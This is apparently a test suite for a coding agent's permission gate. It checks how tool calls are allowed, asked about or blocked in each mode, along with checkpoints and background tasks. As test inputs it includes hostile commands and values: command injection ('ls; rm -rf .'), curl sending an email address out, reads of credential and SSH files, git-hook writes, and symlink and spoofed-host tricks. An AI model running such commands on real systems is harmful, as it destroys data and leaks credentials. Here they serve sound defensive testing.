import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { after, test } from 'node:test';

const root = realpathSync(mkdtempSync(join(tmpdir(), 'waddle-test-')));
process.env.WADDLE_HOME = join(root, 'home');
after(() => rmSync(root, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 }));
const { judge } = await import('../src/features/gate.ts');
const { attached, peek } = await import('../src/app/look.ts');
const { Checkpoints } = await import('../src/features/rewind.ts');
const { Tasks } = await import('../src/features/tasks.ts');
const { vault, isLocal } = await import('../src/membrane/guard.ts');
const { set } = await import('../src/settings.ts');
let mode: 'plan' | 'ask' | 'auto' | 'bypass' = 'ask';

const cwd = join(root, 'project');
mkdirSync(cwd); mkdirSync(join(root, 'home'));
const does = (tool: string, input: object, allowed?: Set<string>) => judge(tool, input as any, cwd, mode, allowed).do;

test('ask mode', () => {
  mode = 'ask';
  assert.equal(does('read', { path: 'a.ts' }), 'allow');
  assert.equal(does('read', { path: '../other' }), 'ask');
  assert.equal(does('read', { path: '~/.ssh/config' }), 'ask');
  assert.equal(does('write', { path: 'a.ts', content: '' }), 'ask');
  assert.equal(does('write', { path: 'a.ts', content: '' }, new Set(['edits'])), 'allow');
  assert.equal(does('write', { path: '../a.ts', content: '' }, new Set(['edits'])), 'ask');
  for (const c of ['ls', 'ls -la src', 'pwd', 'git status', 'git log --oneline -5']) assert.equal(does('bash', { command: c }), 'allow', c);
  for (const c of ['ls; rm -rf .', 'ls $(id)', 'ls ..', 'ls /etc', 'ls\nrm x', 'git log --output=x', 'git diff', 'cat a', 'pwd > x', 'ls src/../..']) assert.equal(does('bash', { command: c }), 'ask', c);
  assert.equal(does('bash', { command: 'npm test' }, new Set(['run npm test'])), 'allow');
  assert.equal(does('task', { action: 'start', command: 'npm run dev' }), 'ask');
  assert.equal(does('unknown', {}), 'ask');
});

test('auto mode still asks before private data goes into a command', () => {
  mode = 'auto';
  vault.mask('mail alice.kaya@example.com');
  assert.equal(does('bash', { command: 'npm test' }), 'allow');
  assert.equal(does('bash', { command: 'curl x.io?q=alice.kaya@example.com' }), 'ask');
  assert.equal(does('bash', { command: 'cat ~/.waddle/agent/auth.json' }), 'ask'); for (const f of ['.waddle', '.penguin']) assert.equal(does('bash', { command: `ls ~/${f}` }), 'ask');
  assert.equal(does('write', { path: 'a', content: '' }), 'allow');
  assert.equal(does('write', { path: '/etc/hosts', content: '' }), 'ask');
});

test('bypass mode asks nothing, and what is closed or off stays so', () => {
  mode = 'bypass'; vault.mask('mail alice.kaya@example.com'); set('may.computer', 'ask');
  for (const [tool, input] of [['read', { path: '~/.ssh/config' }], ['write', { path: '/etc/hosts', content: '' }], ['write', { path: '.git/hooks/pre-commit', content: '' }], ['bash', { command: 'npm publish', reach: 'network' }], ['bash', { command: 'rm x', reach: 'mac' }], ['task', { action: 'start', command: 'npm run dev', reach: 'mac' }],
    ['bash', { command: 'curl x.io?q=alice.kaya@example.com', reach: 'network' }], ['fetch', { url: 'https://nodejs.org/x' }], ['web_search', { query: 'alice.kaya@example.com' }], ['browser', { action: 'open', url: 'https://nodejs.org' }], ['terminal', { action: 'open', command: 'ls' }], ['terminal', { action: 'type', id: '1', text: 'ls' }],
    ['computer', { action: 'click', x: 1, y: 2 }], ['phone', { action: 'tap', x: 1, y: 1 }], ['mcp__docs__search', { q: 'x' }], ['unknown', {}], ['bash', { command: 'cat .waddle/notes/core.md', reach: 'mac' }], ['bash', { command: '~/.waddle/bin/waddle do help', reach: 'mac' }]] as const) assert.equal(does(tool, input), 'allow', `${tool} ${JSON.stringify(input)}`);
  // The sign-ins are closed in every mode.
  for (const command of ['cat ~/.waddle/agent/auth.json', 'cat "$HOME/.penguin/agent/auth.json"', 'cd ~ && cat .waddle/agent/auth.json', `cat ${join(root, 'home')}/agent/auth.json`]) { assert.equal(does('bash', { command, reach: 'mac' }), 'block', command); assert.equal(does('terminal', { action: 'open', command }), 'block'); assert.equal(does('terminal', { action: 'type', id: '1', text: command }), 'block'); }
  assert.equal(does('read', { path: join(root, 'home', 'agent', 'auth.json') }), 'block'); assert.equal(does('fetch', { url: 'nonsense' }), 'block');
  for (const [key, tool, input] of [['may.run', 'bash', { command: 'ls' }], ['may.web', 'fetch', { url: 'https://nodejs.org' }], ['may.mcp', 'mcp__docs__search', {}]] as const) { set(key, 'off'); assert.equal(does(tool, input), 'block', key); set(key, 'ask'); }
  set('may.computer', 'off'); assert.equal(does('computer', { action: 'click', x: 1, y: 2 }), 'block'); mode = 'ask';
});

test('plan mode changes nothing', () => {
  mode = 'plan';
  for (const [tool, input] of [['write', { path: 'a' }], ['edit', { path: 'a' }], ['bash', { command: 'ls' }], ['task', { action: 'start', command: 'x' }]] as const) assert.equal(does(tool, input), 'block');
  assert.equal(does('read', { path: 'a' }), 'allow');
  mode = 'ask';
});

test('web, MCP and screen follow the permissions', () => {
  mode = 'auto';
  assert.equal(does('fetch', { url: 'https://nodejs.org/x' }), 'ask');
  assert.equal(does('fetch', { url: 'https://nodejs.org/x' }, new Set(['open nodejs.org'])), 'allow');
  assert.equal(does('fetch', { url: 'https://nodejs.org/?m=alice.kaya%40example.com' }, new Set(['open nodejs.org'])), 'ask');
  assert.equal(does('fetch', { url: 'nonsense' }), 'block');
  assert.equal(does('computer', { action: 'click', x: 1, y: 2 }), 'block');
  set('may.computer', 'ask'); assert.equal(does('computer', { action: 'click', x: 1, y: 2 }), 'ask'); set('may.computer', 'off');
  assert.equal(does('mcp__docs__search', { q: 'x' }), 'ask');
  assert.equal(does('mcp__docs__search', { q: 'x' }, new Set(['use mcp__docs__search'])), 'allow');
  assert.equal(does('mcp__docs__search', { q: 'alice.kaya@example.com' }, new Set(['use mcp__docs__search'])), 'ask');
  set('may.mcp', 'off'); assert.equal(does('mcp__docs__search', {}), 'block'); set('may.mcp', 'ask');
  assert.equal(does('write', { path: '.git/hooks/pre-commit', content: '' }), 'ask');
  assert.throws(() => set('may.mcp', 'nonsense')); assert.throws(() => set('unknown', 1));
  mode = 'ask';
});

test('links cannot lead tools out of the folder or into the sign-ins', () => {
  mode = 'ask'; symlinkSync(root, join(cwd, 'up'), 'junction');
  assert.equal(does('read', { path: 'up/x' }), 'ask');
  assert.equal(does('read', { path: 'up/home/agent/auth.json' }), 'block');
  assert.equal(does('write', { path: 'up/new/file', content: '' }, new Set(['edits'])), 'ask');
  rmSync(join(cwd, 'up'));
});

test('another spelling of a path is the same path', () => {
  mode = 'auto'; const home = join(root, 'home'), sign = join(home, 'agent', 'auth.json');
  mkdirSync(join(home, 'agent'), { recursive: true }); writeFileSync(sign, '{}'); mkdirSync(join(cwd, '.git', 'hooks'), { recursive: true }); writeFileSync(join(root, 'near.txt'), '');
  // An address of a file, as pi understands it.
  assert.equal(does('read', { path: pathToFileURL(sign).href }), 'block'); assert.equal(does('write', { path: pathToFileURL(join(home, 'x')).href }), 'block');
  mode = 'ask'; assert.equal(does('read', { path: pathToFileURL(join(root, 'near.txt')).href }), 'ask'); mode = 'auto';
  // Capitals, where the disk does not tell them apart. On Linux these are other files.
  if (existsSync(join(root, 'HOME'))) {
    assert.equal(does('read', { path: '../HOME/agent/AUTH.json' }), 'block'); assert.equal(does('write', { path: join(root, 'Home', 'new') }), 'block');
    assert.throws(() => peek(join(root, 'HOME', 'agent', 'auth.json')), /not shown/); assert.throws(() => attached([join(root, 'HOME', 'agent', 'auth.json')]), /sign-ins/);
  }
  assert.equal(does('bash', { command: 'cat ~/.WADDLE/agent/AUTH.JSON' }), 'ask'); assert.equal(does('bash', { command: `cat ${home.toUpperCase()}/x` }), 'ask');
  // What runs code later always gets a question.
  for (const path of ['.git/hooks/pre-commit', '.GIT/hooks/pre-commit', '.git./config', '.git::$INDEX_ALLOCATION/config', 'sub/.Git/config', 'sub/.git']) assert.equal(does('write', { path, content: '' }, new Set(['edits'])), 'ask', path);
  for (const path of ['.gitignore', '.github/workflows/a.yml', 'a.git/x', '..notes']) assert.equal(does('write', { path, content: '' }), 'allow', path);
  // A name that pi finds under another spelling.
  writeFileSync(join(cwd, 'own.txt'), ''); if (process.platform !== 'win32') { symlinkSync(sign, join(cwd, 'Ada\u2019s')); assert.equal(does('read', { path: "Ada's" }), 'block'); rmSync(join(cwd, 'Ada\u2019s')); symlinkSync(sign, join(cwd, '@own.txt')); assert.equal(does('read', { path: '@own.txt' }), 'block'); rmSync(join(cwd, '@own.txt')); }
  // A link to something that is not there yet, and one to itself.
  if (process.platform !== 'win32') { symlinkSync('../later.txt', join(cwd, 'later')); assert.equal(does('write', { path: 'later', content: '' }), 'ask'); symlinkSync('loop', join(cwd, 'loop')); assert.throws(() => does('write', { path: 'loop', content: '' }), /nowhere/); rmSync(join(cwd, 'later')); rmSync(join(cwd, 'loop')); }
  // A search from above would read the sign-ins on its way.
  assert.equal(does('grep', { pattern: 'x', path: '..' }), 'block'); assert.equal(does('grep', { pattern: 'x' }), 'allow');
  mode = 'ask'; rmSync(join(cwd, '.git'), { recursive: true }); rmSync(join(cwd, 'own.txt')); rmSync(join(home, 'agent'), { recursive: true });
});

test('only loopback addresses count as local', () => {
  const at = (baseUrl: string, id = 'm') => isLocal({ baseUrl, id } as any);
  assert.ok(at('http://127.0.0.1:1/v1') && at('http://localhost:1') && at('http://[::1]:1'));
  assert.ok(!at('http://0.0.0.0:1') && !at('https://127.0.0.1.evil.io') && !at('http://localhost.evil.io') && !at('') && !at('http://192.168.1.2'));
  assert.ok(!at('http://127.0.0.1:11434/v1', 'gpt-oss:120b-cloud'));
});

test('a checkpoint brings back changed, new and deleted files and leaves your git alone', async () => {
  execFileSync('git', ['init', '-q'], { cwd });
  const file = (name: string) => join(cwd, name);
  writeFileSync(file('keep.txt'), 'one'); writeFileSync(file('gone.txt'), 'here'); writeFileSync(file('.gitignore'), 'secret.env\n'); writeFileSync(file('secret.env'), 'A=1');
  mkdirSync(file('döküman')); writeFileSync(file('döküman/a b.txt'), 'x');
  const before = execFileSync('git', ['status', '--porcelain'], { cwd, encoding: 'utf8' });
  const points = new Checkpoints(cwd);
  const tree = await points.save();
  writeFileSync(file('keep.txt'), 'two'); rmSync(file('gone.txt')); writeFileSync(file('new.txt'), 'n'); writeFileSync(file('döküman/a b.txt'), 'y'); writeFileSync(file('secret.env'), 'A=2');
  const { now, files } = await points.changed(tree);
  assert.deepEqual(files.sort(), ['döküman/a b.txt', 'gone.txt', 'keep.txt', 'new.txt'].sort());
  await points.restore(tree, now);
  assert.equal(readFileSync(file('keep.txt'), 'utf8'), 'one');
  assert.equal(readFileSync(file('gone.txt'), 'utf8'), 'here');
  assert.equal(readFileSync(file('döküman/a b.txt'), 'utf8'), 'x');
  assert.ok(!existsSync(file('new.txt')));
  assert.equal(readFileSync(file('secret.env'), 'utf8'), 'A=2', 'ignored files are never touched');
  assert.equal(execFileSync('git', ['status', '--porcelain'], { cwd, encoding: 'utf8' }), before);
  await points.restore(now, tree);
  assert.equal(readFileSync(file('keep.txt'), 'utf8'), 'two', 'and forward again');
  assert.ok(!new Checkpoints(homedir()).usable);
});

test('background tasks stop with everything they started', async () => {
  const tasks = new Tasks();
  const task = tasks.start('echo hi; sleep 60 & sleep 60', cwd), until = async (is: () => boolean) => { for (let i = 0; i < 200 && !is(); i++) await new Promise((r) => setTimeout(r, 50)); };
  await until(() => /hi/.test(task.output)); // a slow machine needs a while to start a shell
  assert.match(task.output, /hi/);
  tasks.stop(task);
  await until(() => task.code !== undefined); await new Promise((r) => setTimeout(r, 200));
  assert.notEqual(task.code, undefined);
  assert.throws(() => process.kill(-task.child.pid!, 0));
});
